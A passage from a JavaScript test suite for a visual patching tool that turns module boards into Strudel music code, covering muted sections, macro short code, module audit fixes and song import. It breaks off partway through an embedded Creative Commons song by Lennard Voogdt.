  check('learning path: the parts are in order and FM and the demo board come after them', [...new Set(LESSONS.map((l) => l.section))].join('|') === '1 · Make a beat|2 · Play notes|3 · Shape a sound|4 · Space and mix|5 · Make it move|6 · Finish a track|Extra: FM synthesis|Demo board' && LESSONS.length === 45);
}

{
  const { importStrudel } = await import('../src/importer.js');
  const starts = async (code) => (await evaluate(code, false)).queryArc(0, 12).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.valueOf()}:${h.value.s}`).sort();
  const board = (type, extra = {}) => {
    const a = makeNode('sample', 0, 0, { name: 'bd' }), b = makeNode('sample', 0, 200, { name: 'sd' }), c = makeNode('sample', 0, 400, { name: 'hh' });
    const j = makeNode(type, 300, 100, { n: 3, ...extra }), o = makeNode('output', 600, 100, {});
    b.muted = true;
    return { nodes: [a, b, c, j, o], wires: [a, b, c].map((s, i) => ({ id: 'm' + i, from: { node: s.id, port: 'out' }, to: { node: j.id, port: 'in' + (i + 1) } })).concat({ id: 'mo', from: { node: j.id, port: 'out' }, to: { node: o.id, port: 'in' } }) };
  };
  const seq = compile(board('cat')).code, got = await starts(seq);
  check('muted section: a Sequence keeps its three turns, and the muted one is a rest', got.join() === '0:bd,11:hh,2:hh,3:bd,5:hh,6:bd,8:hh,9:bd' && !/"sd"/.test(seq), seq);
  const arr = compile(board('arrange', { lens: [2, 2, 2, 4, 4, 4] })).code, got2 = await starts(arr);
  check('muted section: an Arrange keeps the muted part\'s cycles', got2.join() === '0:bd,10:hh,11:hh,1:bd,4:hh,5:hh,6:bd,7:bd' && !/"sd"/.test(arr), arr);
  const back = importStrudel(seq);
  check('muted section: the code reads back to the same music', !back.error && !back.report.skipped.length && (await starts(compile(back.graph).code)).join() === got.join(), JSON.stringify(back.report) + compile(back.graph || { nodes: [], wires: [] }).code);
  const all = board('cat'); all.nodes.forEach((n) => { if (n.type === 'sample') n.muted = true; });
  check('muted section: a Sequence with everything muted writes no sound', !/\$: cat/.test(compile(all).code.replace(/^\/\/.*$/gm, '')));
  const once = await starts('s("bd").echo(3, 0.125, 0.5)');
  check('Echo: "times" counts the first hit, as the help now says', once.filter((x) => Number(x.split(':')[0]) < 1).length === 3);
}

// The FM map's waves run down towards the note: each frame shows what was a little higher up the frame before
{
  const { fmFlow, fmStructure } = await import('../src/fmsignals.js');
  const p = { index: 4, harm: 1, index2: 0.8, harm2: 3 }, S = fmStructure(p), N = 192;
  const moved = (t) => {
    const a = fmFlow(p, S, () => 1, t, N).note, b = fmFlow(p, S, () => 1, t + 0.05, N).note;
    let best = 0, err = Infinity;
    for (let d = -20; d <= 20; d++) { let e = 0; for (let n = 30; n < 160; n++) e += (b[n] - a[n - d]) ** 2; if (e < err) { err = e; best = d; } }
    return best;
  };
  const got = [0.01, 0.9, 2.3, 3.4].map(moved);
  check('FM map: the wave travels down the screen, at a steady pace', got.every((d) => d >= 9 && d <= 11), got);
}

// Macros step M3: copies of a saved module written once as register(...), which must play exactly what the long form plays and read back in as modules
{
  const { shortCode } = await import('../src/shortcode.js');
  const { importStrudel } = await import('../src/importer.js');
  const two = (name, parts) => {
    const g = { v: 1, nodes: [], wires: [], groups: [] };
    const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; };
    const wire = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
    const out = add('output');
    parts.forEach(([drum, cutoff], k) => {
      const s = add('sample', { name: drum }), f = add('filter', { cutoff, q: 5 }), r = add('reverb', { room: 0.4 });
      wire(s, f); wire(f, r); wire(r, out);
      g.groups.push({ id: 'g' + k, name, nodes: [f.id, r.id], macro: 'm1', slots: { [f.id]: 's1', [r.id]: 's2' }, own: [] });
    });
    return g;
  };
  const sound = async (code) => (await evaluate(code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => `${+h.whole.begin}|${JSON.stringify(Object.entries(h.value).sort())}`).sort().join('\n');
  const g = two('Warm pad', [['bd*4', 800], ['~ sd', 800], ['hh*8', 800]]), long = compile(g), short = shortCode(long, g);
  check('Short code: three copies of a module are written once', short && short.code.split(".myWarmPad()").length === 4 && short.code.includes("register('myWarmPad', x => x.lpf(800)"), short?.code);
  check('Short code: it plays exactly what the long form plays', short && (await sound(short.code)) === (await sound(long.code)) && (await sound(long.code)).length > 0);
  const back = importStrudel(short.code);
  check('Short code: pasting it back gives the modules, with nothing skipped', !back.error && !back.report.skipped.length && (await sound(compile(back.graph).code)) === (await sound(long.code)), [back.error, back.report.skipped]);
  const split = two('lpf', [['bd', 800], ['sd', 2000], ['hh', 800]]), s2 = shortCode(compile(split), split);
  check('Short code: a copy with different settings stays written out, and a module name cannot land on a Strudel method', s2 && s2.code.split('.myLpf()').length === 3 && s2.code.includes('.lpf(2000)') && (await sound(s2.code)) === (await sound(compile(split).code)), s2?.code);
  const one = two('Solo pad', [['bd', 800]]);
  check('Short code: nothing is offered for a single copy, or a board with no saved modules', shortCode(compile(one), one) === null && shortCode(compile({ ...g, groups: [] }), { ...g, groups: [] }) === null);
}

// Module audit, first batch (handoff 0027: F3, F8, F11, F13)
{
  const { compressRun, reverbShape } = await import('../src/fxpics.js');
  const build = (chainOf) => { const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; chainOf(add, (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } })); return compile(g); };
  const said = (r, re) => r.issues.some((x) => re.test(x.msg));
  const harm = (cabled) => build((add, w) => { const n = add('notetext', { text: 'c3 e3' }), s = add('synth', { wave: 'sine' }), h = add('harmonics', { scope: 'some', accentNotes: [1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0] }), o = add('output'); if (cabled) w(add('numpat', { text: '49 53' }), n, 'p:text'); w(n, s); w(s, h); w(h, o); });
  check('Harmonics: it does not read the typed text of a Note Pattern whose notes come by cable, and says why', said(harm(true), /by cable/) && !harm(true).code.includes('"0.5 0"') && harm(false).code.includes('"0.5 0"'), harm(true).code);
  const chords = (dict) => build((add, w) => { const k = add('key'), c = add('chords', { dict }), s = add('synth'), o = add('output'); w(k, c, 'key'); w(c, s); w(s, o); });
  check('Chords: the left hand list warns about chords it does not hold, and the other lists do not', said(chords('lefthand'), /left hand voicing list has no Cm/) && !said(chords(''), /left hand/) && !said(chords('legacy'), /left hand/), chords('lefthand').issues);
  const trig = (type, p, rhythm) => build((add, w) => { const src = rhythm ? add('hitpattern') : add('notetext', { text: 'c3' }), t = add(type, p), sink = add(rhythm ? 'sample' : 'synth'), o = add('output'); w(src, t, type === 'mixer' ? 'in1' : 'in'); w(t, sink); w(sink, o); });
  const strips = [{ vol: 0.3, pan: 0.5, mute: false, solo: false }];
  check('Rhythm cables: Echo, Loop at, Hurry and a Mixer fader say what is lost, and stay quiet on notes', ['echo', 'loopat', 'hurry'].every((t) => said(trig(t, {}, true), /on a rhythm cable/) && !said(trig(t, {}, false), /on a rhythm cable/)) && said(trig('mixer', { strips }, true), /faders and pans are lost/) && !said(trig('mixer', {}, true), /rhythm cable/) && !said(trig('mixer', { strips }, false), /rhythm cable/));
  const out = (p) => compressRun({ ratio: 4, knee: 0, attack: 0.001, release: 0.1, ...p }, 0.5);
  check('Pictures: a threshold of 0 dB and a room of 0 are drawn as set', out({ threshold: 0 }).every((x) => Math.abs(x.outDb - x.inDb) < 1e-9) && out({ threshold: -20 }).some((x) => x.inDb - x.outDb > 1) && reverbShape({ room: 0, size: 2 }).top === 0 && reverbShape({ room: 0.5, size: 2 }).top > 0.5);
}

// Module audit F4 and F5 (handoff 0027): the master volume scales, and Harmonics says when a sound cannot be kept
{
  const build = (chainOf) => { const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; chainOf(add, (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } })); return compile(g); };
  const levels = async (code) => Object.fromEntries((await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => [h.value.s, h.value.postgain]));
  const r = build((add, w) => { const a = add('sample', { name: 'bd' }), b = add('sample', { name: 'hh' }), c = add('code', { code: '.postgain(0.2)' }), o = add('output', { mvol: 0.5 }); w(a, o); w(b, c); w(c, o); });
  const lv = await levels(r.code);
  check('Master volume: with no Mixer it still scales a part that has its own level', lv.bd === 0.5 && Math.abs(lv.hh - 0.1) < 1e-9, [lv, r.code]);
  const { importStrudel } = await import('../src/importer.js');
  const song = '$: s("bd*2")\nall(x => x.postgain(0.5))', back = importStrudel(song);
  check('Master volume: a pasted song with all(postgain) plays at the same level', !back.error && (await levels(song)).bd === 0.5 && JSON.stringify(await levels(compile(back.graph).code)) === JSON.stringify(await levels(song)), [back.error, compile(back.graph).code]);
  const harm = (wave) => build((add, w) => { const n = add('notetext', { text: 'c3 e3' }), s = add('synth', { wave }), h = add('harmonics', { scope: 'some', accentNotes: [1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0] }), o = add('output'); w(n, s); w(s, h); w(h, o); }).issues.some((x) => /cannot be kept/.test(x.msg));
  check('Harmonics: "only some notes" warns for a piano and not for a basic wave', harm('piano') && !harm('sine') && !harm('sawtooth'));
}

// Module audit, second batch (handoff 0027: F16, F18, F19)
{
  const { noteFilterSource, arpFollows, soundsUpstream } = await import('../src/compile.js');
  const board = (chainOf) => { const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; const ids = chainOf(add, (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } })); return { g, ids, r: compile(g) }; };
  const onsets = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).length;
  const hp = board((add, w) => { const p = add('hitpattern', { text: '  ' }), s = add('sample', { name: 'bd' }), o = add('output'); w(p, s); w(s, o); });
  check('Cleared Hit Pattern is a rest, and says so', (await onsets(hp.r.code)) === 0 && hp.r.issues.some((x) => /Hit Pattern is empty/.test(x.msg)), hp.r.code);
  const blank = board((add, w) => { const s = add('sample', { name: '' }), o = add('output'); w(s, o); });
  check('Cleared sound name plays nothing, and says so', !/s\("bd"\)/.test(blank.r.code) && blank.r.issues.some((x) => /No sound is picked/.test(x.msg)), blank.r.code);
  const empty = board((add, w) => { const t = add('take'), s = add('synth'), a = add('samplesource'), o = add('output'); w(t, s); w(s, o); w(a, o); });
  check('Empty Take and Source say what to do on the card', empty.r.issues.some((x) => /Press Re-record/.test(x.msg)) && empty.r.issues.some((x) => /Paste the address/.test(x.msg)), empty.r.issues);
  const nf = (cabled) => board((add, w) => { const n = add('notetext', { text: 'c3 e3' }), f = add('notefilter', { pcs: [true] }); if (cabled) { const q = add('numpat', { text: '60 64' }); w(q, n, 'p:text'); } w(n, f); return { f }; });
  check('Note filter: its card can tell when the notes arrive by cable', [false, true].map((cabled) => { const c = nf(cabled); return noteFilterSource(c.g, c.ids.f).state; }).join() === 'ok,cable');
  const arp = (style) => board((add, w) => { const c = add('chords', { mode: 'turns' }), a = add('arp', { style }); w(c, a); return { a }; });
  check('Arpeggiate: its card can tell when the chord count comes from the chords', (() => { const x = arp('0 1 2'), y = arp('custom'); return arpFollows(x.g, x.ids.a) && !arpFollows(y.g, y.ids.a); })());
  const two = board((add, w) => { const a = add('samplesource', { src: 'x' }), b = add('samplesource', { src: 'y' }), f = add('filter'), m = add('stack'), sl = add('slice'); w(a, f); w(f, m, 'in1'); w(b, m, 'in2'); w(m, sl); return { sl }; });
  check('Slice: the picture lookup finds every sound through a Filter and a combiner', soundsUpstream(two.g, two.ids.sl.id).length === 2 && two.g.wires.length === 4 && (await import('../src/graph.js')).normalize(structuredClone(two.g)).length === 0, soundsUpstream(two.g, two.ids.sl.id));
}

// Module audit, wording pass (handoff 0027: F12, F15, F23, F25)
{
  const N = await import('../src/naming.js');
  const { MODULES: M, paramName, plainName } = await import('../src/modules.js');
  const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; const w = (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } });
  const s = add('synth'), a = add('scope'), b = add('scope'), o = add('output'); w(add('notetext', { text: 'c3' }), s); w(s, a); w(a, b); w(b, o);
  const said = compile(g).issues.filter((x) => /another Scope further along/.test(x.msg));
  check('Scope: only the one that is taken over says so', said.length === 1 && said[0].node === a.id, said);
  const sum = (t, p) => { const n = makeNode(t, 0, 0, p); return N.summaryOf({ v: 1, nodes: [n], wires: [] }, n); };
  check('Headers: Fast, Slow, Every N and Euclid say what they do', sum('fast', { n: 2 }) === 'rate ×2' && sum('slow', { n: 2 }) === 'duration ×2' && sum('every', { fn: 'rev', n: 4, when: 'last' }) === 'reverse · last of 4' && sum('euclid', { pulses: 12, steps: 8 }) === '8 of 8');
  const ev = M.every.params.find((p) => p.key === 'n');
  check('Every N: the dial is named lastOf when that is what it writes', paramName(ev, { when: 'first' }) === 'every' && paramName(ev, { when: 'last' }) === 'lastOf' && plainName('delay', M.delay.params.find((p) => p.key === 'feedback'), {}) === 'feedback');
  check('Search: a module is found by its other name', N.moduleRank('jux', M.jux, 'stereo copy') === 1 && N.moduleRank('off', M.off, 'offset') === 1);
}

// Module audit, small control changes (handoff 0027, F22)
{
  const { importStrudel } = await import('../src/importer.js');
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 6).filter((h) => h.hasOnset()).map((h) => `${h.whole.begin.toFraction()} ${h.value.s ?? ''} ${h.value.note ?? h.value.n ?? ''}`).sort().join('|');
  for (const song of ['$: s("bd*4").fast(1/3)', '$: s("bd*4").slow(2/3)', '$: s("bd*4").fast(5/3)']) {
    const r = importStrudel(song), code = compile(r.graph).code;
    check('Thirds stay exact through import and code: ' + song.slice(12), !r.error && /(fast|slow)\(\d\/3\)/.test(code) && (await events(code)) === (await events(song)), [r.error, code]);
  }
  const board = (chainOf) => { const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; chainOf(add, (a, b) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port: 'in' } })); return compile(g); };
  const none = board((add, w) => { const q = add('randrhythm', { density: 0, steps: 8 }), s = add('sample', { name: 'bd' }), o = add('output'); w(q, s); w(s, o); });
  const nr = importStrudel(none.code);
  check('Random Rhythm: density 0 never hits, and comes back as a Random Rhythm', (await events(none.code)) === '' && !nr.error && nr.graph.nodes.some((n) => n.type === 'randrhythm' && n.params.density === 0), none.code);
  const one = board((add, w) => { const q = add('randnotes', { range: 1 }), s = add('synth'), o = add('output'); w(q, s); w(s, o); });
  const or = importStrudel(one.code);
  check('Random Notes: a range of 1 plays only the root, and comes back as Random Notes', new Set((await evaluate(one.code, false)).queryArc(0, 4).filter((h) => h.hasOnset()).map((h) => String(h.value.note ?? h.value.n))).size === 1 && !or.error && or.graph.nodes.some((n) => n.type === 'randnotes' && n.params.range === 1), one.code);
}

// ---------- importing: only the part no module can hold stays as code (a real song's two bass lines) ----------
{
  const { importStrudel: imp } = await import('../src/importer.js');
  const SC = '"<C2:phrygian!7 D2:phrygian C2:phrygian!4 D2:phrygian!2 E2:phrygian D2:phrygian>"';
  const bass1 = `$: n("<[0 0 7 0 2 0 -3 -1]*2 >").scale(${SC})   .s("triangle").ftype("ladder") .lpf(160) .lpq(25) .lpenv(perlin.range(1, 6).slow(4)).lpd(.15).lps(0)  .velocity("<1 .6 .6>*16")   .decay(.15).sustain(0)   .sometimesBy(.1, x => x.add(note(24)))   .distort("1.5:.6")   .delay("1.002:.34:.35")   .room(slider(1.504,0.1,2))   .orbit(2).gain(4)   .mask("<0!8 1!56>")   .color("magenta")`;
  const bass2 = `$: n("<[0 0 7 0 2 0 -3 -1]*2 >").scale(${SC})   .s("sawtooth").ftype("ladder") .lpf(sine.range(600,16000).slow(8)) .lpq(sine.range(30,10).slow(16)) .lpenv(perlin.range(1, 6).slow(4)).lpd(.15).lps(0)  .velocity("<1 .6 .6>*16")   .decay(.15).sustain(0)   .sometimesBy(.1, x => x.add(note(12)))   .distort("1.5:.6")   .delay(".2:.34:.35")   .room(slider(4,0.1,4))   .orbit(2).gain(2)   .mask("<0!16 1!48>")   .color("#cc55aa")`;
  const evs = async (c) => (await evaluate(c, false)).queryArc(0, 12).filter((h) => h.hasOnset()).map((h) => { const v = { ...h.value }; delete v.color; if (v.lpattack === 0.001) delete v.lpattack; /* written out, but it is what Strudel uses when only the decay and sustain of the filter envelope are named */ return `${h.whole.begin.toFraction()}-${h.whole.end.toFraction()} ${JSON.stringify(Object.entries(v).sort())}`; }).sort().join('|');
  const types = (g) => g.nodes.map((n) => n.type);
  for (const [name, src] of [['bass one', bass1], ['bass two', bass2]]) {
    const r = imp(src);
    const t = types(r.graph);
    check(`Import (a real song, ${name}): nothing is Strudel Code (pattern); a changing Key, the 16-step Melody Sequencer, the Instrument, filter, Sometimes, distortion, delay, reverb, mask, orbit and colour are all modules, and only the per-cycle velocity pattern stays as a small code box`,
      !r.error && r.report.skipped.length === 0 && !t.includes('codesource') && t.filter((x) => x === 'code').length === 1 && ['key', 'melody', 'synth', 'filter', 'sometimes', 'distortion', 'delay', 'reverb', 'mask', 'orbit', 'color'].every((x) => t.includes(x))
      && r.graph.nodes.find((x) => x.type === 'key').params.prog.startsWith('<C2:phrygian!7') && r.graph.nodes.find((x) => x.type === 'melody').params.steps === 16);
    const out = compile(r.graph).code;
    check(`Import (a real song, ${name}): the board plays exactly what the pasted line plays (12 cycles, every event and control)`, (await evals(src)) === (await evals(out)));
  }
  async function evals(c) { return evs(c); }
  const one = imp(bass1).graph, syn = one.nodes.find((n) => n.type === 'synth');
  check('Import (a real song): the sound-maker numbers (decay, sustain, gain) are the Instrument\'s own dials, and the velocity pattern is the only code', syn.params.decay === 0.15 && syn.params.sustain === 0 && syn.params.gain === 4 && /^\s*\.velocity\("<1 \.6 \.6>\*16"\)\s*$/.test(one.nodes.find((n) => n.type === 'code').params.code));
  check('Import: a scale that changes as the song goes (<C2:phrygian!7 D2:phrygian>) is a Key with a scale-changes text, the octave stays in the text, and a Chord Sequencer on it says it uses the first key', (() => { const k = imp('$: n("0 2 4").scale("<C2:minor!3 D2:minor>").s("sawtooth")').graph; const t = k.nodes.find((n) => n.type === 'key'); const c = compile(k).code; return t && t.params.prog === '<C2:minor!3 D2:minor>' && /\.scale\("<C2:minor!3 D2:minor>"\)/.test(c) && !/transpose/.test(c); })());
  check('Import: a whole pattern that is one bracket ([a b c d]*2) is read as that many steps', (() => { const m = imp('$: note("[c3 e3 g3]*2").s("sawtooth")').graph.nodes.find((n) => n.type === 'melody'); return m && m.params.steps === 6; })());
  check('Import: Strudel .color("magenta") becomes a Color module (#ff00ff) that writes the colour back and plays the same', one.nodes.find((n) => n.type === 'color')?.params.color === '#ff00ff' && /\.color\("#ff00ff"\)/.test(compile(one).code));
  check('Color lines: a Color module paints its own line (back and on), not a shared Key or the Stack and Output that join lines, and a muted Color paints nothing', await (async () => {
    const { colorLines } = await import('../src/graph.js');
    const mk = (t, p = {}) => makeNode(t, 0, 0, p), key = mk('key'), m1 = mk('melody'), s1 = mk('synth'), c1 = mk('color', { color: '#ff0000' }), m2 = mk('melody'), s2 = mk('synth'), c2 = mk('color', { color: '#00ff00' }), st = mk('stack'), out = mk('output');
    const W = (a, b, p = 'in') => ({ id: a.id + b.id + p, from: { node: a.id, port: 'out' }, to: { node: b.id, port: p } });
    const g = { v: 1, nodes: [key, m1, s1, c1, m2, s2, c2, st, out], wires: [W(key, m1, 'key'), W(key, m2, 'key'), W(m1, s1), W(s1, c1), W(m2, s2), W(s2, c2), W(c1, st, 'in1'), W(c2, st, 'in2'), W(st, out)] };
    const L = colorLines(g), same = (ids, c) => ids.every((x) => L.get(x.id) === c);
    const muted = colorLines({ ...g, nodes: g.nodes.map((n) => (n.id === c1.id ? { ...n, muted: true } : n)) });
    return same([m1, s1, c1], '#ff0000') && same([m2, s2, c2], '#00ff00') && !L.has(key.id) && !L.has(st.id) && !L.has(out.id) && !muted.has(m1.id) && muted.get(m2.id) === '#00ff00';
  })());
  check('Import: an unknown colour name is still left out with a note, and the line still plays', imp('$: s("bd").color("notacolour")').report.notes.some((x) => /color/.test(x)) && !imp('$: s("bd").color("notacolour")').graph.nodes.some((n) => n.type === 'color'));
  check('Import: a line that cannot start with a plain sound stays whole (no half-split)', (() => { const g = imp('$: n("<0 1>").scale("<C:major Xx:minor>").add(note(12)).lpf(400)').graph; return g.nodes.some((n) => n.type === 'codesource') && !g.nodes.some((n) => n.type === 'filter'); })());
  check('Delay "level:time:feedback" in one string is read as the three dials', (() => { const d = imp('$: s("bd").delay("0.5:0.25:0.4")').graph.nodes.find((n) => n.type === 'delay'); return d && d.params.mix === 0.5 && d.params.time === 0.25 && d.params.feedback === 0.4; })());
  check('A velocity or loudness pattern may start with a dot (.6 is 0.6)', imp('$: note("c3 e3").s("sawtooth").velocity(".6 1")').report.skipped.length === 0);
  check('Filter resonance and filter envelope can be driven by a cable (a wave on lpq and lpenv), and the code says so',
    (() => { const r = imp('$: note("c3").s("sawtooth").lpf(400).ftype("ladder").lpq(sine.range(5,20).slow(4)).lpenv(perlin.range(1,6).slow(4))'); const c = compile(r.graph).code; return r.report.skipped.length === 0 && /\.lpq\(sine\.range\(5, 20\)/.test(c) && /\.lpenv\(perlin/.test(c); })());
}

// Review 0029, the two blockers: a blank Source keeps its turn (as a rest) in Arrange and Sequence; a sparse pasted rhythm keeps its exact hits
{
  const { importStrudel } = await import('../src/importer.js');
  const onsets = async (c, to) => (await evaluate(c, false)).queryArc(0, to).filter((h) => h.hasOnset()).map((h) => h.whole.begin.toFraction()).join(',');
  for (const [type, extra] of [['arrange', { n: 2, lens: [2, 1] }], ['cat', { n: 2 }]]) {
    const g = { v: 1, nodes: [], wires: [] };
    const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; };
    const w = (a, b, port) => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } });
    const blank = add('sample', { name: '' }), sd = add('sample', { name: 'sd' }), comb = add(type, extra), out = add('output');
    w(blank, comb, 'in1'); w(sd, comb, 'in2'); w(comb, out, 'in');
    const code = compile(g).code, got = await onsets(code, 6);
    check(`Blank Source in ${type}: the other section still lands on its own cycle`, type === 'arrange' ? got === '2,5' : got === '1,3,5', [got, code]);
  }
  for (const rt of ['x*16?0.9999', 'x*16?0.98', 'x*16?0.9804']) {
    const song = `$: s("bd").struct("${rt}")`, r = importStrudel(song), code = compile(r.graph).code;
    check('Sparse rhythm keeps its exact hits: ' + rt, !r.error && (await onsets(code, 400)) === (await onsets(song, 400)), [r.error, code]);
  }
}

// Review 0029, the other findings (F3 to F12)
{
  const { editableNumbers, numberTarget } = await import('../src/codenums.js');
  const { importStrudel } = await import('../src/importer.js');
  const { soundsUpstream, arpFollows, noteFilterSource } = await import('../src/compile.js');
  const { ratio, thirdStops } = await import('../src/modules.js');
  const build = (chainOf) => { const g = { v: 1, nodes: [], wires: [] }; const add = (t, p) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; }; const ids = chainOf(add, (a, b, port = 'in') => g.wires.push({ id: 'w' + g.wires.length, from: { node: a.id, port: 'out' }, to: { node: b.id, port } })); return { g, ids, r: compile(g) }; };
  // F3: the numbers-only code panel finds the master volume and a written third
  const song = importStrudel('$: s("bd*4").fast(1/3)\nall(x => x.postgain(0.5))'), cs = compile(song.graph);
  const nums = editableNumbers(cs).map((e) => cs.code.slice(e.from, e.to));
  check('Code panel: the master volume and a third such as 1/3 are editable numbers', nums.includes('0.5') && nums.includes('1/3'), [nums, cs.code]);
  const fastSeg = editableNumbers(cs).find((e) => cs.code.slice(e.from, e.to) === '1/3'), tgt = numberTarget(song.graph, fastSeg.seg, fastSeg.call, 1 / 3);
  check('Code panel: a typed 1/3 stays an exact third', tgt && tgt.value === 1 / 3 && ratio(tgt.value) === '1/3', tgt);
  // F4: a near-third is not rewritten as a third; thirds on the dial and in the code panel share their stops
  check('Fast and Slow: 0.33334 stays a decimal, 1/3 stays a third', ratio(0.33334) === '0.333' && ratio(1 / 3) === '1/3' && thirdStops({ step: 0.25 }, { min: 0.25, max: 2 }).includes(1 / 3));
  const mac = build((add, w) => { const m = add('macro', { mode: 'multiply' }), f = add('fast', { n: 1 / 3 }), s = add('sample', { name: 'bd' }), o = add('output'); w(m, f, 'p:n'); w(s, f); w(f, o); });
  check('Macro on a third: the base rate is written as a third', /\.mul\(1\/3\)/.test(mac.r.code), mac.r.code);
  // F5: the Slice lookup only counts sounds that are heard
  const sl = build((add, w) => { const a = add('samplesource', { src: 'x' }), b = add('samplesource', { src: 'y' }), m = add('stack'), s = add('slice'), o = add('output'); b.muted = true; w(a, m, 'in1'); w(b, m, 'in2'); w(m, s); w(s, o); return { s }; });
  check('Slice: a muted source is not counted as a sound the picture should show', soundsUpstream(sl.g, sl.ids.s.id).length === 1, soundsUpstream(sl.g, sl.ids.s.id).map((u) => u.params.src));
  // F7: a Scope is only called silent when every played route goes through another Scope
  const sc = (both) => build((add, w) => { const s = add('sample', { name: 'bd' }), a = add('scope'), b = add('scope'), o = add('output'); w(s, a); w(a, b); w(b, o); if (both) w(a, o); }).r.issues.filter((x) => /shows nothing/.test(x.msg)).length;
  const dead = build((add, w) => { const s = add('sample', { name: 'bd' }), a = add('scope'), b = add('scope'), o = add('output'); w(s, a); w(a, o); w(a, b); }).r.issues.filter((x) => /shows nothing/.test(x.msg)).length;
  check('Scope warning: one scope after another warns once; a second route to the Output, or a dead end, does not', sc(false) === 1 && sc(true) === 0 && dead === 0, [sc(false), sc(true), dead]);
  // F10: only the styles that are sized by the chord say so
  const arp = (style) => build((add, w) => { const c = add('chords', { mode: 'turns' }), a = add('arp', { style }); w(c, a); return { a }; });
  check('Arpeggiate: a fixed style does not claim to follow the chord', ['0 1 2', '2 1 0', '0 1 2 1'].every((st) => { const x = arp(st); return arpFollows(x.g, x.ids.a); }) && !(() => { const x = arp('0 2 1 2'); return arpFollows(x.g, x.ids.a); })());
  // F11: a note name without its octave is not a list the filter can read
  const nf = build((add, w) => { const n = add('notetext', { text: 'c g' }), f = add('notefilter', { pcs: [true] }); w(n, f); return { f }; });
  check('Note filter: "c g" (no octaves) is not a list it can read', noteFilterSource(nf.g, nf.ids.f).state === 'other' && !/mask\("c g"\)/.test(nf.r.code), nf.r.code);
  const hm = build((add, w) => { const n = add('notetext', { text: 'c g' }), s = add('synth', { wave: 'piano' }), h2 = add('harmonics', { scope: 'some', base: 'user', accentNotes: [1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0] }), o = add('output'); w(n, s); w(s, h2); w(h2, o); });
  check('Harmonics: no "plain tone" warning when the mask cannot be built', !hm.r.issues.some((x) => /plain tone/.test(x.msg)), hm.r.issues.map((x) => x.msg));
  // F12: the rhythm Mixer warning only counts strips that play
  const mx = (muted) => build((add, w) => { const a = add('rhythm'), b = add('rhythm'), m = add('mixer', { n: 2, strips: [{ vol: 0.2, pan: 0.5, mute: muted, solo: false }, { vol: 1, pan: 0.5, mute: false, solo: false }] }), s = add('sample', { name: 'bd' }), o = add('output'); w(a, m, 'in1'); w(b, m, 'in2'); w(m, s); w(s, o); }).r.issues.filter((x) => /rhythm cable/.test(x.msg)).length;
  check('Mixer on a rhythm cable: a muted strip with a fader setting does not trigger the warning', mx(false) === 1 && mx(true) === 0, [mx(false), mx(true)]);
}

// Helpers with settings (D139), a real song: "Strudeldudel" by Lennard Voogdt (CC BY-NC-SA), written with helper functions that take default arguments,
// a destructured settings object, `options.x ?? "default"`, `flag ? a : []`, a `scales` object, register()ed methods and `.when(true, ...)`
{
  const { importStrudel } = await import('../src/importer.js');
  const song = `/*
@title Strudeldudel
@by Lennard Voogdt
@license CC BY-NC-SA
*/
setcps(78/60)

register('withAsdr', x => x.attack(saw.range(0, 0.05).fast(6)).decay(rand.range(0.1, 0.3)).sustain(0))
register('withLpfVib', (a, b, x) => x.lpf(saw.range(a, b).slow(16)).lpq(0).vib(1).vibmod(.1))
register('mainTempo', x => x.cpm(cpm))

let synth = (noteIndices, { scale = scales.synth, sound = "sawtooth", release = 3 } = {}) => 
  n(noteIndices)
  .scale(scale).sound(sound).release(release)

let bassSynth = (noteIndices, options = {}) =>
  synth(noteIndices, options)
  .attack(0)
  .decay("<0.2>")
  .sustain(0)
  .withLpfVib(options.lpfA ?? "100", options.lpfB ?? "300")
  .room(0.1)

let chordSynth = (noteIndices, options = {}) =>
  synth(noteIndices, options)
  .withLpfVib(options.lpfA ?? "500", options.lpfB ?? "800")
  .withAsdr()

let melody = (notesIndices) => notesIndices.n()
    .sound("gm_electric_guitar_muted, gm_synth_strings_2, gm_overdriven_guitar")
    .withLpfVib("500", "8000")
    .pan(rand)
    .room(1).rsize(15)
    .attack(0).decay(0.2).sustain(0).release(0)

let scales = {
  melody: "<F3:major> | <F4:major>",
  bass: "F2:major", 
  altMelody: "F5:major",
  synth: "F3:major:pentatonic",
}

let intro = stack(
  sound("brown").gain(0.4),
  chordSynth("<{0 3 5 2} {0 1 3 5} {0 1 <3!3 5b> 2} {0 1 3 2}>", {release: saw.range(0, 4).slow(16)})
     .pan("0.1 0.5 0.9").gain(0.8).color('yellow')
     .lpf(saw.range(0, 500).slow(16))
)

let part1 = ({ withBass = true}) => stack(
